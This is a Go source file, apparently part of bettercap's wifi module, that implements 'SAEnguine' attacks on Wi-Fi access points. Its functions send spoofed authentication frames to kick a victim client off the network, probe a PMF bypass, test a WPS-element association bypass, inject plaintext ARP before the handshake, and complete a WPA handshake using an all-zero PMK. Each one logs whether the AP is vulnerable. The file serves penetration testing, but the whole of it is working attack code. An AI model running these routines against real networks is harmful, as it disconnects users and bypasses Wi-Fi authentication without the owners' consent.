//go:build linux

package wifi

import (
	"bytes"
	"context"
	"crypto/rand"
	"errors"
	"fmt"
	"net"
	"time"

	"github.com/bettercap/bettercap/v2/modules/wifi/wpa"
)

func (mod *WiFiModule) newSaenguineBypass(parent context.Context, link *saenguineLink, target *saenguineTarget, opts *saenguineOptions, sta []byte) *saenguineBypass {
	return &saenguineBypass{
		mod:    mod,
		ctx:    parent,
		link:   link,
		target: target,
		opts:   opts,
		bssid:  append([]byte(nil), target.bssid...),
		sta:    append([]byte(nil), sta...),
		ssid:   []byte(target.ssid),
		seq:    0x0ff,
	}
}

func (mod *WiFiModule) runSaenguineKick(parent context.Context, target *saenguineTarget, victim net.HardwareAddr, alg int, opts *saenguineOptions) error {
	link, err := mod.openSaenguineLink(parent, target)
	if err != nil {
		return err
	}
	defer link.close()
	b := mod.newSaenguineBypass(parent, link, target, opts, mod.iface.HW)
	link.drain()
	frame := wpa.BuildAuthFrame(b.bssid, victim, uint16(alg), 1, 0, nil, 1)
	if err := link.send(frame); err != nil {
		return err
	}
	sentAt := time.Now()
	b.logf("sent spoofed authentication frame (algorithm %d, Address 2 = %s) to %s", alg, victim, target.bssid)
	seen := 0
	deadline := time.Now().Add(6 * time.Second)
	for time.Now().Before(deadline) {
		left := time.Until(deadline)
		rx, ok := link.recv(left)
		if !ok {
			break
		}
		if rx.at.Before(sentAt) || len(rx.frame) < 26 {
			continue
		}
		if !bytes.Equal(rx.frame[4:10], victim) {
			continue
		}
		reason, ok := wpa.ParseReasonCode(rx.frame)
		if !ok {
			continue
		}
		kind := "disassociation"
		if rx.frame[0] == 0xc0 {
			kind = "deauthentication"
		}
		seen++
		b.logf("access point -> victim: %s, reason %d", kind, reason)
		if seen >= 3 {
			break
		}
	}
	if seen > 0 {
		b.logf("RESULT: AP is vulnerable to SAEnguine client-removal attack; the access point now treats the victim as not authenticated")
	} else {
		b.logf("RESULT: AP is not vulnerable to SAEnguine client-removal attack; no deauthentication towards the victim seen")
	}
	return nil
}

func (mod *WiFiModule) runSaenguineKick4(parent context.Context, target *saenguineTarget, victim net.HardwareAddr, opts *saenguineOptions) error {
	link, err := mod.openSaenguineLink(parent, target)
	if err != nil {
		return err
	}
	defer link.close()
	sta := append([]byte(nil), mod.iface.HW...)
	b := mod.newSaenguineBypass(parent, link, target, opts, sta)
	b.zero6 = make([]byte, 6)
	b.zero32 = make([]byte, 32)
	link.drain()

	status, ok := b.openAuth(time.Second)
	b.logf("sender authentication status=%d got=%v", status, ok)
	rsn := wpa.BuildRSNIECaps([]byte{wpa.AKMPSK}, wpa.PmfCapable)
	elements := append(append(append([]byte{}, rsn...), wpa.MTKTail()...), wpa.MTKWSCShort()...)
	assocStatus, aid, got := b.associate(elements, false, 1500*time.Millisecond)
	if got {
		b.logf("sender association (WPS-element path): status %d AID %d", assocStatus, aid)
	} else {
		b.logf("sender association (WPS-element path): no response seen")
	}

	frame := wpa.BuildFourAddressKeyless(b.bssid, b.sta, victim, 1)
	frameCopy := append([]byte(nil), frame...)
	if err := link.send(frameCopy); err != nil {
		return err
	}
	sentAt := time.Now()
	b.logf("ONE 4-address frame sent (Address 2 = sender %s, Address 4 = victim %s)", net.HardwareAddr(b.sta), victim)
	seen := 0
	deadline := time.Now().Add(6 * time.Second)
	for time.Now().Before(deadline) {
		rx, ok := link.recv(time.Until(deadline))
		if !ok {
			break
		}
		if rx.at.Before(sentAt) || len(rx.frame) < 26 {
			continue
		}
		if !bytes.Equal(rx.frame[4:10], victim) || !bytes.Equal(rx.frame[10:16], b.bssid) {
			continue
		}
		reason, ok := wpa.ParseReasonCode(rx.frame)
		if !ok {
			continue
		}
		kind := "disassociation"
		if rx.frame[0] == 0xc0 {
			kind = "deauthentication"
		}
		seen++
		b.logf("access point -> victim: %s, reason %d", kind, reason)
		if seen >= 3 {
			break
		}
	}
	if seen > 0 {
		b.logf("RESULT: AP is vulnerable to SAEnguine client-removal attack; the access point now treats the victim as not authenticated")
	} else {
		b.logf("RESULT: AP is not vulnerable to SAEnguine client-removal attack; no deauthentication towards the victim seen")
	}
	_ = link.send(wpa.BuildDeauthFrame(b.bssid, b.sta, 3, b.nextSeq()))
	return nil
}

func (mod *WiFiModule) runSaenguinePMF(parent context.Context, target *saenguineTarget, victim net.HardwareAddr, opts *saenguineOptions) error {
	link, err := mod.openSaenguineLink(parent, target)
	if err != nil {
		return err
	}
	defer link.close()
	b := mod.newSaenguineBypass(parent, link, target, opts, mod.iface.HW)
	link.drain()
	ssid := []byte(target.ssid)
	if len(ssid) > 32 {
		return errors.New("SSID longer than 32 bytes")
	}
	countReplies := func(victim []byte, window time.Duration, since time.Time) int {
		n := 0
		deadline := time.Now().Add(window)
		for {
			left := time.Until(deadline)
			if left <= 0 {
				break
			}
			select {
			case <-parent.Done():
				return n
			default:
			}
			rx, ok := link.recv(left)
			if !ok {
				break
			}
			if rx.at.Before(since) || len(rx.frame) < 24 {
				continue
			}
			f := rx.frame
			if !bytes.Equal(f[4:10], victim) {
				continue
			}
			if f[0] == 0xd0 && f[1]&0x40 != 0 && f[1]&0x08 == 0 {
				n++
			}
		}
		return n
	}
	base := countReplies(victim, 3*time.Second, time.Time{})
	b.logf("baseline: %d protected action frame(s) from the access point to the victim in 3 s", base)
	rounds := 3
	got := map[byte]int{0x05: 0, 0x85: 0}
	for r := 0; r < rounds; r++ {
		for _, cat := range []byte{0x05, 0x85} {
			body := []byte{4, byte(0x40 + r), 0, byte(len(ssid))}
			body = append(body, ssid...)
			seq := uint16(0x700 + 2*r)
			if cat&0x80 != 0 {
				seq++
			}
			frame := wpa.BuildActionFrame(b.bssid, victim, cat, body, seq)
			sentAt := time.Now()
			if err := link.send(frame); err != nil {
				return err
			}
			n := countReplies(victim, 500*time.Millisecond, sentAt)
			if n > 0 {
				got[cat]++
			}
			if n > 0 {
				b.logf("round %d category %#04x: access point replied to victim (%d frame(s))", r+1, cat, n)
			} else {
				b.logf("round %d category %#04x: no reply", r+1, cat)
			}
			time.Sleep(time.Second)
		}
	}
	switch {
	case got[0x85] > 0 && got[0x05] == 0:
		b.logf("RESULT: AP is vulnerable to SAEnguine PMF bypass; the unprotected request with category 0x85 was answered in %d of %d rounds, the control never", got[0x85], rounds)
	case got[0x85] > 0 && got[0x05] > 0:
		b.logf("RESULT: inconclusive, replies followed the control as well")
	default:
		b.logf("RESULT: AP is not vulnerable to SAEnguine PMF bypass; no reply to the test frame")
	}
	return nil
}

func (mod *WiFiModule) runSaenguineWPS(parent context.Context, target *saenguineTarget, opts *saenguineOptions) error {
	link, err := mod.openSaenguineLink(parent, target)
	if err != nil {
		return err
	}
	defer link.close()
	base := append([]byte(nil), mod.iface.HW...)
	if len(base) != 6 {
		return errors.New("invalid station address")
	}
	b := mod.newSaenguineBypass(parent, link, target, opts, base)
	link.drain()
	psk := wpa.BuildRSNIECaps([]byte{wpa.AKMPSK}, wpa.PmfCapable)
	tail := wpa.MTKTail()
	short := wpa.MTKWSCShort()
	variants := []struct {
		label    string
		elements []byte
	}{
		{"A RSN(PSK)", append(append([]byte{}, psk...), tail...)},
		{"B RSN(PSK)+WPS", append(append(append([]byte{}, psk...), tail...), short...)},
		{"C no RSN+WPS", append(append([]byte{}, tail...), short...)},
		{"D no RSN no WPS", tail},
	}
	accepted := map[byte]bool{}
	used := make([][]byte, 0, len(variants))
	for n, variant := range variants {
		sta := append([]byte(nil), base...)
		sta[5] = byte((int(sta[5]) + n) & 0xff)
		b.sta = sta
		used = append(used, sta)
		authStatus, authGot := b.openAuth(time.Second)
		status, aid, got := b.associate(variant.elements, false, 1500*time.Millisecond)
		if got && status == 0 {
			accepted[variant.label[0]] = true
		}
		if got {
			b.logf("%s from %s: auth=%v status=%d association status=%d AID=%d", variant.label, net.HardwareAddr(sta), authGot, authStatus, status, aid)
		} else {
			b.logf("%s from %s: auth=%v status=%d association no response seen", variant.label, net.HardwareAddr(sta), authGot, authStatus)
		}
		time.Sleep(500 * time.Millisecond)
	}
	if accepted['D'] {
		b.logf("RESULT: inconclusive, this access point accepts an association without any security element")
	} else if accepted['C'] || (accepted['B'] && !accepted['A']) {
		which := "B"
		if accepted['B'] && accepted['C'] {
			which = "B and C"
		} else if accepted['C'] {
			which = "C"
		}
		b.logf("RESULT: AP is vulnerable to SAEnguine WPS-element association bypass; request without any security element (D) is refused but adding a WPS element (%s) gets accepted", which)
	} else {
		if accepted['B'] && accepted['A'] {
			b.logf("note: variant B was accepted because its RSN element is valid on this WPA2 network (variant A is also accepted)")
		}
		b.logf("RESULT: AP is not vulnerable to SAEnguine WPS-element association bypass; no request carrying the WPS element bypassed RSN validation")
	}
	for _, sta := range used {
		_ = link.send(wpa.BuildDeauthFrame(b.bssid, sta, 3, b.nextSeq()))
	}
	return nil
}

func (mod *WiFiModule) runSaenguinePreauth(parent context.Context, target *saenguineTarget, senderIP, targetIP []byte, opts *saenguineOptions) error {
	link, err := mod.openSaenguineLink(parent, target)
	if err != nil {
		return err
	}
	defer link.close()
	sta := append([]byte(nil), mod.iface.HW...)
	b := mod.newSaenguineBypass(parent, link, target, opts, sta)
	link.drain()
	status, ok := b.openAuth(time.Second)
	b.logf("authentication status=%d got=%v", status, ok)
	elements := append(wpa.BuildRSNIECaps([]byte{wpa.AKMPSK}, 0), wpa.MTKTail()...)
	assocStatus, aid, got := b.associate(elements, false, 1500*time.Millisecond)
	if got {
		b.logf("WPA2-PSK association: status %d AID %d", assocStatus, aid)
	} else {
		b.logf("WPA2-PSK association: no response seen")
	}
	for k := 0; k < 3; k++ {
		frame := wpa.BuildDataToAP(b.bssid, b.sta, saenguineBcast, 0x0806, wpa.ARPPayload(b.sta, senderIP, targetIP), b.nextSeq())
		if err := link.send(frame); err != nil {
			return err
		}
		b.logf("plaintext ARP request sent (who-has %s tell %s)", ipString(targetIP), ipString(senderIP))
		time.Sleep(50 * time.Millisecond)
	}
	time.Sleep(400 * time.Millisecond)
	b.logf("three unencrypted ARP requests sent from %s; check the AP ARP/bridge tables", net.HardwareAddr(b.sta))
	time.Sleep(1500 * time.Millisecond)
	b.logf("RESULT: inconclusive from the air; if the AP ARP/bridge tables do not list %s the AP is not vulnerable to SAEnguine attack", net.HardwareAddr(b.sta))
	_ = link.send(wpa.BuildDeauthFrame(b.bssid, b.sta, 3, b.nextSeq()))
	return nil
}

func (mod *WiFiModule) runSaenguineStale(parent context.Context, target *saenguineTarget, staMAC net.HardwareAddr, opts *saenguineOptions) error {
	link, err := mod.openSaenguineLink(parent, target)
	if err != nil {
		return err
	}
	defer link.close()
	sta := append([]byte(nil), staMAC...)
	b := mod.newSaenguineBypass(parent, link, target, opts, sta)
	b.zero6 = make([]byte, 6)
	b.zero32 = make([]byte, 32)
	link.drain()
	authStatus, _ := b.openAuth(time.Second)
	b.logf("1 authentication status=%d", authStatus)
	rsn := wpa.BuildRSNIECaps([]byte{wpa.AKMSAE}, wpa.PmfRequired)
	assocStatus, aid, got := b.associate(rsn, false, 1500*time.Millisecond)
	if got {
		b.logf("2 association RSN{SAE, PMF required} no PMKID: status %d AID %d", assocStatus, aid)
	} else {
		b.logf("2 association RSN{SAE, PMF required} no PMKID: no response seen")
	}
	if !got || assocStatus != 0 {
		b.logf("RESULT: AP is not vulnerable to SAEnguine stale-SAE attack; association refused (expected for an address without a stale SAE record)")
		return nil
	}
	m1, m1At, ok := b.waitM1(4 * time.Second)
	if !ok {
		b.logf("RESULT: AP is not vulnerable to SAEnguine stale-SAE attack; association accepted but no message 1 seen on the air")
		return nil
	}
	b.logf("3 message 1 received over the air: ANonce %x replay %d", m1.Nonce, m1.Replay)
	_ = m1At
	snonce := make([]byte, 32)
	if _, err := rand.Read(snonce); err != nil {
		return err
	}
	ptk := wpa.DerivePTKSHA256(b.zero32, net.HardwareAddr(b.bssid), net.HardwareAddr(b.sta), m1.Nonce[:], snonce, 16)
	eapM2, err := wpa.BuildEAPOLM2Raw(m1.Replay, snonce, rsn, ptk.KCK[:])
	if err != nil {
		return err
	}
	frameM2 := wpa.BuildDataToAP(b.bssid, b.sta, b.bssid, 0x888e, eapM2, b.nextSeq())
	if err := link.send(frameM2); err != nil {
		return err
	}
	sentM2 := time.Now()
	var m3 wpa.MtkEAPOLKey
	gotM3 := false
	_, ok = link.waitFor(3*time.Second, func(rx saenguineRx) bool {
		if rx.at.Before(sentM2) || len(rx.frame) < 24 {
			return false
		}
		if !bytes.Equal(rx.frame[4:10], b.sta) || !bytes.Equal(rx.frame[10:16], b.bssid) {
			return false
		}
		k, ok := wpa.ParseEAPOLKeyFromFrame(rx.frame)
		if !ok || k.Info&0x01c0 != 0x01c0 {
			return false
		}
		m3 = k
		gotM3 = true
		return true
	})
	if !gotM3 {
		b.logf("RESULT: AP is not vulnerable to SAEnguine stale-SAE attack; no message 3 (message 2 was not accepted)")
		return nil
	}
	zeroed := append([]byte(nil), m3.Raw...)
	if len(zeroed) >= 97 {
		for i := 81; i < 97; i++ {
			zeroed[i] = 0
		}
	}
	var kckArr [16]byte
	copy(kckArr[:], ptk.KCK[:])
	mic, err := wpa.EAPOLMIC(wpa.MICVersionAKMDefined, kckArr, zeroed)
	if err == nil && len(mic) >= 16 {
		verified := bytes.Equal(mic[:16], m3.MIC[:])
		b.logf("4 message 3 received (key info %#06x, %d bytes key data); MIC verifies under all-zero PMK: %v", m3.Info, m3.KeyDataLen, verified)
		if resolved, err := wpa.BuildEAPOLM4Raw(m3.Replay, ptk.KCK[:]); err == nil {
			frameM4 := wpa.BuildDataToAP(b.bssid, b.sta, b.bssid, 0x888e, resolved, b.nextSeq())
			_ = link.send(frameM4)
			time.Sleep(600 * time.Millisecond)
		}
		if verified {
			b.logf("RESULT: AP is vulnerable to SAEnguine stale-SAE attack; the access point completed its side of the handshake with PMK = 0^32 (message 3 authenticated with the zero-PMK key)")
		} else {
			b.logf("RESULT: AP is not vulnerable to SAEnguine stale-SAE attack; message 3 MIC did not verify under the zero PMK")
		}
	}
	return nil
}

func (mod *WiFiModule) dispatchSaenguineKick(parent context.Context, targetName, victimStr string, alg int, opts *saenguineOptions) error {
	target, err := mod.resolveSaenguineTarget(targetName)
	if err != nil {
		return err
	}
	victim, err := net.ParseMAC(victimStr)
	if err != nil {
		return fmt.Errorf("invalid victim MAC %q: %v", victimStr, err)
	}
	if alg != 0 && alg != 1 {
		return fmt.Errorf("algorithm must be 0 or 1")
	}
	if opts == nil {
		opts = defaultSaenguineOptions()
	}
	return mod.runSaenguineKick(parent, target, victim, alg, opts)
}
